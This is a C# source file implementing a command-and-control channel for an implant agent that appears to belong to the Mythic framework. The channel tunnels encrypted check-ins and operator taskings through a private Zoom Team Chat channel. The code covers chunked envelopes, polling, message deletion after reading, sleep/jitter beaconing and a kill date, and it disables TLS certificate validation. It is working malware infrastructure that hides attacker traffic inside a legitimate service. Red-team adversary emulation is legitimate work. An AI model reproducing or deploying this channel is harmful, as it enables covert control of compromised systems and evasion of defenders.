using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;
using System.Globalization;
using System.Net;
using System.Net.Http.Headers;
using System.Net.Security;
using System.Text.Json;

namespace Agent.Profiles
{
    // Zoom Team Chat C2 profile.
    //
    // Uses the Zoom Team Chat REST API (Server-to-Server OAuth) as a duplex
    // message bus over a single private channel. The agent posts AES-encrypted
    // checkin/get_tasking payloads to the channel as chunked JSON envelopes
    // (t = "O"); the Mythic-side "zoom" C2 profile polls the channel, relays
    // complete blobs to Mythic, and posts the encrypted responses back
    // (t = "I", addressed to this agent's correlation id). A background receive
    // loop consumes the responses.
    //
    // Crypto is end-to-end between the agent and Mythic via ICryptoManager; the
    // wire only ever carries opaque base64.
    public class ZoomProfile : IProfile
    {
        public string Name => "zoom";
        public IAgentConfig agentConfig { get; set; }
        public ICryptoManager crypt { get; set; }
        private IMessageManager messageManager { get; set; }
        private ILogger logger { get; set; }

        // ---- C2 parameters (populated from ZoomProfileConfig) ----
        private string accountId;
        private string clientId;
        private string clientSecret;
        private string userId;
        private string channelId;
        private string apiBase;
        private string oauthBase;

        // ---- wire protocol constants ----
        private const string DIR_AGENT_TO_SERVER = "O";   // consumed by the Mythic bridge
        private const string DIR_SERVER_TO_AGENT = "I";   // produced by the Mythic bridge
        private const int CHUNK_SIZE = 3000;              // base64 chars per chat message (< 4096 limit)
        private const int RECEIVE_POLL_MS = 3000;         // background receiver poll interval
        private const int CHECKIN_WAIT_MS = 60000;        // how long to wait for the checkin response
        private const int LIST_PAGE_SIZE = 50;            // Zoom max page_size for listing messages
        private const int MAX_LIST_PAGES = 100;           // safety cap against pagination loops
        private static readonly TimeSpan MESSAGE_LOOKBACK_WINDOW = TimeSpan.FromHours(24);
        private static readonly TimeSpan MESSAGE_CLOCK_SKEW_BUFFER = TimeSpan.FromMinutes(5);
        private int receivePollMs = RECEIVE_POLL_MS;
        private int checkinWaitMs = CHECKIN_WAIT_MS;
        private readonly Func<DateTime> _utcNow = () => DateTime.UtcNow;

        // ---- runtime state ----
        private readonly string _correlationId = Guid.NewGuid().ToString();
        private HttpClient _client { get; set; }
        private readonly SemaphoreSlim _tokenLock = new(1, 1);
        private string _token = string.Empty;
        private DateTime _tokenExpiry = DateTime.MinValue;

        private CancellationTokenSource cancellationTokenSource { get; set; } = new();
        private readonly TaskCompletionSource<CheckinResponse> _checkinTcs = new(TaskCreationOptions.RunContinuationsAsynchronously);
        private volatile bool _checkedIn = false;
        private readonly HashSet<string> _processedJobs = new();
        private readonly Queue<string> _processedJobOrder = new();
        private const int MAX_PROCESSED_JOBS = 1000;
        private readonly object _receiverLock = new();
        private Task? _receiverTask;
        private int _receiverStarted = 0;
        private int currentAttempt = 0;
        private int maxAttempts = 10;

        public bool HasBeaconFailed { get; private set; }
        public event EventHandler<TaskingReceivedArgs>? SetTaskingReceived;

        public ZoomProfile(IAgentConfig config, ICryptoManager crypto, ILogger logger, IMessageManager messageManager)
            : this(config, crypto, logger, messageManager, ZoomProfileConfig.Default)
        {
        }

        internal ZoomProfile(
            IAgentConfig config,
            ICryptoManager crypto,
            ILogger logger,
            IMessageManager messageManager,
            ZoomProfileConfig profileConfig,
            HttpMessageHandler? handler = null)
        {
            ArgumentNullException.ThrowIfNull(profileConfig);

            this.agentConfig = config;
            this.crypt = crypto;
            this.logger = logger;
            this.messageManager = messageManager;
            this.accountId = profileConfig.AccountId;
            this.clientId = profileConfig.ClientId;
            this.clientSecret = profileConfig.ClientSecret;
            this.userId = profileConfig.UserId;
            this.channelId = profileConfig.ChannelId;
            this.apiBase = profileConfig.ApiBase;
            this.oauthBase = profileConfig.OAuthBase;

            HttpMessageHandler effectiveHandler = handler ?? new HttpClientHandler
            {
                ServerCertificateCustomValidationCallback = HttpClientHandler.DangerousAcceptAnyServerCertificateValidator
            };
            this._client = new HttpClient(effectiveHandler);
            this._client.Timeout = TimeSpan.FromSeconds(30);

            this.logger.Debug("[zoom] profile loaded");
        }

        internal ZoomProfile(
            IAgentConfig config,
            ICryptoManager crypto,
            ILogger logger,
            IMessageManager messageManager,
            HttpMessageHandler handler,
            string oauthBase,
            string apiBase,
            string accountId = "acct",
            string clientId = "cid",
            string clientSecret = "csec",
            string userId = "bot@example.com",
            string channelId = "chan",
            int receivePollMs = RECEIVE_POLL_MS,
            int checkinWaitMs = CHECKIN_WAIT_MS,
            int maxAttempts = 10,
            Func<DateTime>? utcNowProvider = null)
        {
            this.agentConfig = config;
            this.crypt = crypto;
            this.logger = logger;
            this.messageManager = messageManager;
            this.oauthBase = oauthBase;
            this.apiBase = apiBase;
            this.accountId = accountId;
            this.clientId = clientId;
            this.clientSecret = clientSecret;
            this.userId = userId;
            this.channelId = channelId;
            this.receivePollMs = receivePollMs;
            this.checkinWaitMs = checkinWaitMs;
            this.maxAttempts = maxAttempts;
            this._utcNow = utcNowProvider ?? (() => DateTime.UtcNow);
            this._client = new HttpClient(handler);
        }

        // ===================== Zoom REST API =====================

        private async Task<string?> GetToken(CancellationToken ct)
        {
            if (!string.IsNullOrEmpty(_token) && DateTime.UtcNow < _tokenExpiry.AddMinutes(-5))
            {
                return _token;
            }

            await _tokenLock.WaitAsync(ct);
            try
            {
                if (!string.IsNullOrEmpty(_token) && DateTime.UtcNow < _tokenExpiry.AddMinutes(-5))
                {
                    return _token;
                }

                string basic = Convert.ToBase64String(System.Text.Encoding.ASCII.GetBytes($"{clientId}:{clientSecret}"));
                string url = $"{oauthBase.TrimEnd('/')}/token";
                using HttpRequestMessage req = new HttpRequestMessage(HttpMethod.Post, url);
                req.Headers.Authorization = new AuthenticationHeaderValue("Basic", basic);
                req.Content = new FormUrlEncodedContent(new Dictionary<string, string>
                {
                    { "grant_type", "account_credentials" },
                    { "account_id", accountId },
                });
                using HttpResponseMessage resp = await _client.SendAsync(req, ct);
                string body = await resp.Content.ReadAsStringAsync(ct);
                if (!resp.IsSuccessStatusCode)
                {
                    this.logger.Debug($"[zoom] OAuth failed: {(int)resp.StatusCode}");
                    return null;
                }
                using JsonDocument doc = JsonDocument.Parse(body);
                if (!doc.RootElement.TryGetProperty("access_token", out var tokenEl))
                {
                    return null;
                }
                _token = tokenEl.GetString() ?? string.Empty;
                int expiresIn = doc.RootElement.TryGetProperty("expires_in", out var exp) ? exp.GetInt32() : 3600;
                _tokenExpiry = DateTime.UtcNow.AddSeconds(expiresIn);
                return string.IsNullOrEmpty(_token) ? null : _token;
            }
            catch (Exception e)
            {
                this.logger.Debug($"[zoom] OAuth error: {e.Message}");
                return null;
            }
            finally
            {
                _tokenLock.Release();
            }
        }

        private string? GetMessagesBaseUrl()
        {
            string trimmedUserId = userId?.Trim() ?? string.Empty;
            if (string.IsNullOrEmpty(trimmedUserId) ||
                string.Equals(trimmedUserId, "me", StringComparison.OrdinalIgnoreCase))
            {
                this.logger.Debug("[zoom] Invalid user_id: Server-to-Server OAuth requires an explicit Zoom user ID or email, not 'me'.");
                return null;
            }

            return $"{apiBase.TrimEnd('/')}/chat/users/{Uri.EscapeDataString(trimmedUserId)}/messages";
        }

        private async Task<string?> SendChatMessage(string text, CancellationToken ct)
        {
            string? baseUrl = GetMessagesBaseUrl();
            if (string.IsNullOrEmpty(baseUrl))
            {
                return null;
            }

            string? token = await GetToken(ct);
            if (string.IsNullOrEmpty(token))
            {
                return null;
            }

            using HttpRequestMessage req = new HttpRequestMessage(HttpMethod.Post, baseUrl);
            req.Headers.Authorization = new AuthenticationHeaderValue("Bearer", token);
            req.Content = new StringContent(
                WireJson.Serialize(new { message = text, to_channel = channelId }),
                System.Text.Encoding.UTF8,
                "application/json");
            using HttpResponseMessage resp = await _client.SendAsync(req, ct);
            if (!resp.IsSuccessStatusCode)
            {
                return null;
            }
            string body = await resp.Content.ReadAsStringAsync(ct);
            try
            {
                using JsonDocument doc = JsonDocument.Parse(body);
                return doc.RootElement.TryGetProperty("id", out var idEl) ? idEl.GetString() : null;
            }
            catch
            {
                return null;
            }
        }

        private async Task<List<ZoomChatMessage>> ListChatMessages(CancellationToken ct)
        {
            List<ZoomChatMessage> result = new();
            string? baseUrl = GetMessagesBaseUrl();
            if (string.IsNullOrEmpty(baseUrl))
            {
                return result;
            }

            DateTime nowUtc = _utcNow();
            string fromUtc = nowUtc.Subtract(MESSAGE_LOOKBACK_WINDOW).ToString("yyyy-MM-ddTHH:mm:ssZ", CultureInfo.InvariantCulture);
            string toUtc = nowUtc.Add(MESSAGE_CLOCK_SKEW_BUFFER).ToString("yyyy-MM-ddTHH:mm:ssZ", CultureInfo.InvariantCulture);
            string baseQuery = $"{baseUrl}?to_channel={Uri.EscapeDataString(channelId)}&page_size={LIST_PAGE_SIZE}&from={fromUtc}&to={toUtc}";

            HashSet<string> seenIds = new(StringComparer.Ordinal);
            HashSet<string> seenTokens = new(StringComparer.Ordinal);
            string? nextPageToken = null;

            for (int page = 0; page < MAX_LIST_PAGES; page++)
            {
                string? token = await GetToken(ct);
                if (string.IsNullOrEmpty(token))
                {
                    break;
                }

                string url = string.IsNullOrEmpty(nextPageToken)
                    ? baseQuery
                    : $"{baseQuery}&next_page_token={Uri.EscapeDataString(nextPageToken)}";

                (bool ok, string? next) = await FetchMessagePageAsync(url, token, result, seenIds, ct);
                if (!ok || string.IsNullOrEmpty(next) || !seenTokens.Add(next))
                {
                    break;
                }

                nextPageToken = next;
            }

            return result;
        }

        private async Task<(bool Success, string? NextPageToken)> FetchMessagePageAsync(
            string url,
            string bearerToken,
            List<ZoomChatMessage> target,
            HashSet<string> seenIds,
            CancellationToken ct)
        {
            using HttpRequestMessage req = new HttpRequestMessage(HttpMethod.Get, url);
            req.Headers.Authorization = new AuthenticationHeaderValue("Bearer", bearerToken);
            using HttpResponseMessage resp = await _client.SendAsync(req, ct);
            if (!resp.IsSuccessStatusCode)
            {
                return (false, null);
            }

            string body = await resp.Content.ReadAsStringAsync(ct);
            try
            {
                using JsonDocument doc = JsonDocument.Parse(body);
                AppendMessagesFromPage(doc.RootElement, target, seenIds);
                string? next = doc.RootElement.TryGetProperty("next_page_token", out var tokenEl)
                    ? tokenEl.GetString()
                    : null;
                return (true, next);
            }
            catch
            {
                return (false, null);
            }
        }

        private static void AppendMessagesFromPage(JsonElement root, List<ZoomChatMessage> target, HashSet<string> seenIds)
        {
            if (!root.TryGetProperty("messages", out var msgs) || msgs.ValueKind != JsonValueKind.Array)
            {
                return;
            }

            foreach (var m in msgs.EnumerateArray())
            {
                string id = m.TryGetProperty("id", out var idEl) ? idEl.GetString() ?? "" : "";
                if (!string.IsNullOrEmpty(id) && !seenIds.Add(id))
                {
                    continue;
                }

                target.Add(new ZoomChatMessage
                {
                    id = id,
                    message = m.TryGetProperty("message", out var msgEl) ? msgEl.GetString() ?? "" : "",
                });
            }
        }

        private async Task DeleteChatMessage(string id, CancellationToken ct)
        {
            try
            {
                string? baseUrl = GetMessagesBaseUrl();
                if (string.IsNullOrEmpty(baseUrl))
                {
                    return;
                }

                string? token = await GetToken(ct);
                if (string.IsNullOrEmpty(token))
                {
                    return;
                }

                string url = $"{baseUrl}/{Uri.EscapeDataString(id)}?to_channel={Uri.EscapeDataString(channelId)}";
                using HttpRequestMessage req = new HttpRequestMessage(HttpMethod.Delete, url);
                req.Headers.Authorization = new AuthenticationHeaderValue("Bearer", token);
                using HttpResponseMessage resp = await _client.SendAsync(req, ct);
            }
            catch
            {
            }
        }

        // ===================== Envelope / chunking =====================

        private static List<string> Chunk(string s)
        {
            List<string> chunks = new();
            if (string.IsNullOrEmpty(s))
            {
                chunks.Add("");
                return chunks;
            }
            for (int i = 0; i < s.Length; i += CHUNK_SIZE)
            {
                chunks.Add(s.Substring(i, Math.Min(CHUNK_SIZE, s.Length - i)));
            }
            return chunks;
        }

        // Posts an encrypted blob to the channel as one or more chunked envelopes
        // addressed from this agent (correlation id) to Mythic.
        private async Task<bool> PostEncrypted(string direction, string encrypted, CancellationToken ct)
        {
            string job = Guid.NewGuid().ToString();
            List<string> chunks = Chunk(encrypted);
            for (int seq = 0; seq < chunks.Count; seq++)
            {
                string envelope = WireJson.Serialize(new ZoomEnvelope
                {
                    t = direction,
                    c = _correlationId,
                    j = job,
                    s = seq,
                    n = chunks.Count,
                    d = chunks[seq],
                });
                string? sentId = await SendChatMessage(envelope, ct);
                if (string.IsNullOrEmpty(sentId))
                {
                    return false;
                }
            }
            return true;
        }

        private static bool TryParseEnvelope(string text, out ZoomEnvelope env)
        {
            env = new ZoomEnvelope();
            if (string.IsNullOrEmpty(text) || !text.TrimStart().StartsWith("{"))
                return false;
            try
            {
                env = WireJson.Deserialize<ZoomEnvelope>(text) ?? new ZoomEnvelope();
                return env.t == DIR_AGENT_TO_SERVER || env.t == DIR_SERVER_TO_AGENT;
            }
            catch
            {
                env = new ZoomEnvelope();
                return false;
            }
        }

        // ===================== Receive loop =====================

        private void EnsureReceiver()
        {
            if (Volatile.Read(ref _receiverStarted) != 0)
            {
                return;
            }

            lock (_receiverLock)
            {
                if (Interlocked.CompareExchange(ref _receiverStarted, 1, 0) != 0)
                {
                    return;
                }

                // Capture the token now: the loop must observe the CTS it started
                // with, never a replacement installed by a later StartBeacon.
                CancellationToken ct = cancellationTokenSource.Token;
                _receiverTask = Task.Run(() => ReceiveLoop(ct));
            }
        }

        private async Task ReceiveLoop(CancellationToken ct)
        {
            while (!ct.IsCancellationRequested)
            {
                try
                {
                    await ProcessInbound(ct);
                }
                catch
                {
                }
                try
                {
                    await Task.Delay(this.receivePollMs, ct);
                }
                catch
                {
                    return;
                }
            }
        }

        private async Task ProcessInbound(CancellationToken ct)
        {
            List<ZoomChatMessage> messages = await ListChatMessages(ct);
            // Group SERVER_TO_AGENT envelopes addressed to us, by job id.
            Dictionary<string, JobBucket> jobs = new();
            foreach (var msg in messages)
            {
                if (!TryParseEnvelope(msg.message, out ZoomEnvelope env))
                    continue;
                if (env.t != DIR_SERVER_TO_AGENT || env.c != _correlationId || env.j == null)
                    continue;
                if (!jobs.TryGetValue(env.j, out JobBucket? bucket))
                {
                    bucket = new JobBucket { total = env.n };
                    jobs[env.j] = bucket;
                }
                bucket.chunks[env.s] = env.d ?? "";
                bucket.ids.Add(msg.id);
            }

            foreach (var kv in jobs)
            {
                string job = kv.Key;
                JobBucket bucket = kv.Value;
                if (_processedJobs.Contains(job))
                    continue;
                if (bucket.total <= 0 || bucket.chunks.Count != bucket.total)
                    continue;

                var orderedParts = new string[bucket.total];
                bool complete = true;
                for (int i = 0; i < bucket.total; i++)
                {
                    if (!bucket.chunks.TryGetValue(i, out var part))
                    {
                        complete = false;
                        break;
                    }
                    orderedParts[i] = part;
                }
                if (!complete)
                    continue;

                _processedJobs.Add(job);
                _processedJobOrder.Enqueue(job);
                while (_processedJobOrder.Count > MAX_PROCESSED_JOBS)
                {
                    _processedJobs.Remove(_processedJobOrder.Dequeue());
                }

                string encrypted = string.Concat(orderedParts);

                // burn-after-read
                foreach (string id in bucket.ids)
                {
                    await DeleteChatMessage(id, ct);
                }

                string plain = crypt.Decrypt(encrypted);
                if (string.IsNullOrEmpty(plain))
                    continue;

                if (!_checkedIn)
                {
                    var response = JsonSerializer.Deserialize(plain, CheckinResponseJsonContext.Default.CheckinResponse) ?? new CheckinResponse();
                    _checkedIn = true;
                    _checkinTcs.TrySetResult(response);
                }
                else
                {
                    GetTaskingResponse? gtr = JsonSerializer.Deserialize(plain, GetTaskingResponseJsonContext.Default.GetTaskingResponse);
                    if (gtr != null)
                    {
                        TaskingReceivedArgs tra = new TaskingReceivedArgs(gtr);
                        this.SetTaskingReceived?.Invoke(this, tra);
                    }
                }
            }
        }

        // ===================== IProfile =====================

        public async Task<CheckinResponse> Checkin(Checkin checkin)
        {
            EnsureReceiver();

            string encrypted = crypt.Encrypt(JsonSerializer.Serialize(checkin, CheckinJsonContext.Default.Checkin));
            try
            {
                if (!await PostEncrypted(DIR_AGENT_TO_SERVER, encrypted, cancellationTokenSource.Token))
                {
                    return new CheckinResponse() { status = "failed" };
                }
            }
            catch (Exception e)
            {
                this.logger.Debug($"[zoom] checkin post failed: {e.Message}");
                return new CheckinResponse() { status = "failed" };
            }

            try
            {
                return await _checkinTcs.Task.WaitAsync(TimeSpan.FromMilliseconds(this.checkinWaitMs), cancellationTokenSource.Token);
            }
            catch (TimeoutException)
            {
                return new CheckinResponse() { status = "failed" };
            }
            catch (OperationCanceledException)
            {
                return new CheckinResponse() { status = "failed" };
            }
        }

        public async Task StartBeacon()
        {
            // Reuse existing CTS so ReceiveLoop stops when StopBeacon() is called.
            this.HasBeaconFailed = false;
            this.currentAttempt = 0;

            Task? priorReceiver = null;
            lock (_receiverLock)
            {
                if (this.cancellationTokenSource.IsCancellationRequested)
                {
                    // Swap the CTS but remember the old receiver: its loop must fully
                    // unwind (on its own captured token) before a new one starts, or
                    // both run concurrently against _processedJobs/_processedJobOrder.
                    priorReceiver = _receiverTask;
                    _receiverTask = null;
                    this.cancellationTokenSource.Dispose();
                    this.cancellationTokenSource = new CancellationTokenSource();
                    Interlocked.Exchange(ref _receiverStarted, 0);
                }
            }

            if (priorReceiver is not null)
            {
                try
                {
                    await priorReceiver.ConfigureAwait(false);
                }
                catch
                {
                }
            }

            this._checkedIn = true;
            EnsureReceiver();

            while (!cancellationTokenSource.Token.IsCancellationRequested)
            {
                if (this.agentConfig.killDate <= DateTime.Now)
                {
                    this.StopBeacon();
                    break;
                }

                try
                {
                    await Task.Delay(Misc.GetSleep(this.agentConfig.sleep, this.agentConfig.jitter) * 1000, cancellationTokenSource.Token);
                }
                catch (OperationCanceledException)
                {
                    break;
                }

                try
                {
                    string payload = messageManager.GetPendingOutboundPayload() ?? messageManager.GetAgentResponseString();
                    messageManager.SetPendingOutboundPayload(payload);
                    string encrypted = crypt.Encrypt(payload);
                    if (await PostEncrypted(DIR_AGENT_TO_SERVER, encrypted, cancellationTokenSource.Token))
                    {
                        messageManager.SetPendingOutboundPayload(null);
                        this.currentAttempt = 0;
                    }
                    else
                    {
                        this.currentAttempt++;
                    }
                }
                catch (Exception e)
                {
                    this.logger.Debug($"[zoom] beacon tick failed: {e.Message}");
                    this.currentAttempt++;
                }

                if (this.currentAttempt >= this.maxAttempts)
                {
                    this.HasBeaconFailed = true;
                    this.cancellationTokenSource.Cancel();
                }
            }
        }

        public bool StopBeacon()
        {
            this.cancellationTokenSource.Cancel();
            return true;
        }

        // ===================== Helpers =====================

        private class ZoomEnvelope
        {
            public string? t { get; set; }
            public string? c { get; set; }
            public string? j { get; set; }
            public int s { get; set; }
            public int n { get; set; }
            public string? d { get; set; }
        }

        private class ZoomChatMessage
        {
            public string id { get; set; } = string.Empty;
            public string message { get; set; } = string.Empty;
        }

        private class JobBucket
        {
            public int total;
            public Dictionary<int, string> chunks = new();
            public List<string> ids = new();
        }
    }
}
